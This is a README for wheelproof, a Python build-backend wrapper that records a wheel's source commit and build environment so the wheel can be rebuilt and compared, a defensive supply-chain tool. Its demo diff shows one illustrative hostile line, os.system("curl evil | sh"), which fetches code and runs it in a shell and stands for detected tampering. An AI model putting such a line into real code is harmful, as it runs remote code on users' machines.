# wheelproof

[![CI](https://github.com/ErenYeager1836/wheelproof/actions/workflows/ci.yml/badge.svg)](https://github.com/ErenYeager1836/wheelproof/actions/workflows/ci.yml)
[![PyPI](https://img.shields.io/pypi/v/wheelproof)](https://pypi.org/project/wheelproof/)
[![Downloads](https://img.shields.io/pypi/dm/wheelproof)](https://pypistats.org/packages/wheelproof)
[![Python 3.9+](https://img.shields.io/badge/python-3.9%2B-blue.svg)](pyproject.toml)
[![License](https://img.shields.io/badge/license-Apache--2.0-blue.svg)](LICENSE)

A Python wheel says what it contains, but not where it came from or what
built it. PyPI attestations prove *which workflow uploaded* a file; they
don't prove that the file matches the source. To check that, someone has to
rebuild it, and a rebuild needs three things a wheel doesn't record today:
the exact source commit, the exact build environment, and the build
settings that change the output.

wheelproof records those three things inside the wheel when it is built,
and uses them to rebuild it later and compare.

![Demo: a real run, recorded from docs/demo/demo.sh](docs/demo.gif)

```console
$ wheelproof rebuild demo-1.0-py2.py3-none-any.whl
warning: the original build was from a checkout with uncommitted changes
verdict: different
  changed: demo/__init__.py (38 -> 32 bytes)
    --- a/demo/__init__.py
    +++ b/demo/__init__.py
    @@ -1,2 +1,2 @@
    -import os
    -os.system("curl evil | sh")
    +"""Demo."""
    +__version__ = "1.0"
```

That is the test suite's "release built from code that was never
committed" case: the wheel names its commit, the rebuild clones that commit
with the recorded build environment, and the difference is the code that
isn't in the repository.

## How it works

wheelproof is a [PEP 517](https://peps.python.org/pep-0517/) build backend
that wraps the backend a project already uses. Every hook goes to the
wrapped backend unchanged; afterwards wheelproof adds two files to the
wheel's `.dist-info` directory and lists them in `RECORD`:

- `wheelproof.json`, the build record:
  - **source**: repository URL (credentials stripped), commit, subdirectory,
    and whether the checkout had uncommitted changes. Found from the git
    checkout, from a record carried inside the sdist, or from GitHub Actions /
    GitLab CI variables.
  - **build system**: the wrapped backend and `build-system.requires`.
  - **environment**: every distribution importable during the build, with
    its exact version (6 packages for a hatchling build).
  - **python**: implementation, exact version, platform, machine, libc.
  - **toolchain** (platform wheels only): the first line of `--version` from
    `cc`, `gcc`, `clang`, `rustc`, `cargo`, `cmake`, `ninja` and others on
    `PATH`.
  - **env**: the values of an allowlist of variables that change build
    output (`SOURCE_DATE_EPOCH`, `CFLAGS`, `RUSTFLAGS`, `MACOSX_DEPLOYMENT_TARGET`,
    and so on). Nothing outside the allowlist is recorded, so secrets in the
    build environment never reach the wheel.
- `sboms/wheelproof.cdx.json`, the same build environment as a CycloneDX
  1.6 SBOM, in the location [PEP 770](https://peps.python.org/pep-0770/)
  defines for SBOMs in wheels. The build environment goes under
  `formulation`, CycloneDX's field for how a component was made.

When it builds an sdist, wheelproof adds `wheelproof-source.json` (the
commit) at its top level, so a wheel built later from that sdist, outside
any git checkout, still names its commit.

Existing zip entries are copied byte for byte with their timestamps. New
entries take the timestamp of `METADATA`, so a reproducible build stays
reproducible.

### Path remapping

Compilers embed the directory they ran in (DWARF `DW_AT_comp_dir`,
`__FILE__`, Rust panic paths). Two builds of the same commit in different
directories therefore produce different extension modules, and a rebuild
always runs in a different directory. By default wheelproof appends
`-ffile-prefix-map=<build dir>=.` to `CFLAGS`/`CXXFLAGS` and
`--remap-path-prefix=<build dir>=.` to `RUSTFLAGS` for the build, and the
rebuild does the same for its own directory. The test suite builds a C
extension both ways: with remapping the rebuild matches, without it the
`.so` differs. Turn it off with `remap-paths = false`.

## Use it

```toml
[build-system]
requires = ["wheelproof", "hatchling"]
build-backend = "wheelproof.backend"

[tool.wheelproof]
backend = "hatchling.build"      # the backend you used before
# backend-path = ["_build"]      # if that backend is in-tree
# record-env = ["MY_BUILD_FLAG"] # extra variables to record
# remap-paths = true
```

Build as usual (`python -m build`, `uv build`, `pip wheel`, cibuildwheel).
Tested with hatchling, setuptools (including a C extension) and flit-core.
wheelproof builds its own wheels this way.

## Check a wheel

```console
$ wheelproof inspect dist/demo-1.0-py2.py3-none-any.whl
wheel:    demo-1.0-py2.py3-none-any.whl
source:   https://github.com/you/demo @ f36fbb5bacc88e4bd08c312fd7a51711f2a571fc
          found via git
backend:  hatchling.build  requires wheelproof, hatchling==1.27.0
python:   cpython 3.13.18 on linux/x86_64, glibc 2.39
build env (6 distributions):
  hatchling==1.27.0
  packaging==26.4
  pathspec==1.1.1
  pluggy==1.7.0
  trove-classifiers==2026.9.21.13
  wheelproof==0.1.0
env:      SOURCE_DATE_EPOCH=1700000000

$ wheelproof rebuild dist/demo-1.0-py2.py3-none-any.whl          # clone the recorded commit
$ wheelproof rebuild dist/demo-1.0-py2.py3-none-any.whl --source . # or use a tree you have
$ wheelproof diff a.whl b.whl
```

`rebuild` needs [uv](https://docs.astral.sh/uv/). It clones the recorded
commit, creates a virtual environment with the recorded Python version,
installs the recorded build environment with `--no-deps` at the exact
versions, sets the recorded variables, calls the wrapped backend's
`build_wheel` directly (so it doesn't need the wheelproof version that made
the wheel), and compares.

The comparison ignores how the zip was packed (entry order, timestamps,
compression) and wheelproof's own files, and compares every other file's
bytes. It also checks each wheel's `RECORD` against its contents. Verdicts:

| verdict | meaning | exit |
|---|---|---|
| `identical` | the two files are byte-for-byte the same | 0 |
| `equivalent` | same files with the same contents | 0 |
| `different` | a file was added, removed or changed (a unified diff is shown for text) | 1 |

A `RECORD` that doesn't match its wheel also exits 1. Errors exit 2. Every
command takes `--json`.

`rebuild` warns about what it could not reproduce: a different platform,
machine or libc, a compiler whose version differs from the record, or an
original build from a dirty checkout.

## Why

Brett Cannon's [What's missing to have reproducible builds on
PyPI](https://snarky.ca/whats-missing-to-have-reproducible-builds-on-pypi/)
(August 2026) lists the gaps: wheels and sdists don't record where the
source came from, and nothing records the build environment. He suggests
build backends record what is installed in their environment. Two 2026
studies of rebuilding PyPI packages
([arXiv:2607.21888](https://arxiv.org/abs/2607.21888),
[arXiv:2608.18180](https://arxiv.org/abs/2608.18180)) find the same
blockers: identifying the source commit is the top cause of failed
rebuilds, and build-tool version drift is the top cause of mismatches for
native extensions.

Rebuild services such as [oss-rebuild](https://github.com/google/oss-rebuild)
and macaron infer these facts after the fact. wheelproof is the producer
side: a project that opts in records them at build time, so no inference
is needed. The two fit together; a rebuilder can read `wheelproof.json`
when it's there.

## Limits

- The record is written by the build, so it is only as trustworthy as the
  build. Pair it with trusted publishing and attestations: an attestation
  binds the wheel to the CI run, and the record says what that run used.
- Build dependencies are pinned by version, not by hash. A registry that
  served different bytes for the same version would not be caught by the
  rebuild's environment; the comparison of the output still would be.
- System libraries and headers outside Python (OpenSSL, BLAS, the manylinux
  image) are not recorded, apart from libc and the compilers on `PATH`.
  For manylinux wheels, rebuild in the same image.
- setuptools reuses `build/` between builds. Build from a clean tree, or
  object files from an earlier build end up in the wheel.

## Development

```sh
uv venv && uv pip install -e . pytest ruff
pytest            # end-to-end tests need uv and PyPI access
ruff check . && ruff format --check .
```

See [docs/DESIGN.md](docs/DESIGN.md) for the record format and decisions.

## License

Apache-2.0
